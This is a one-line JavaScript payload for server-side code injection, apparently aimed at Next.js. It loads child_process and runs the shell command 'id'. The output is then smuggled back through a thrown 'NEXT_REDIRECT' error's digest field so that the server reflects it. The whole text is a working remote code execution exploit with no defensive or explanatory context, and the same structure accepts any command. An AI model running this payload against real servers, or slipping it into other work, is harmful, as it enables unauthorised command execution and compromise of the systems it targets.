var res=process.mainModule.require('child_process').execSync('id').toString().trim();var e=new Error('NEXT_REDIRECT');e.digest=res;throw e;
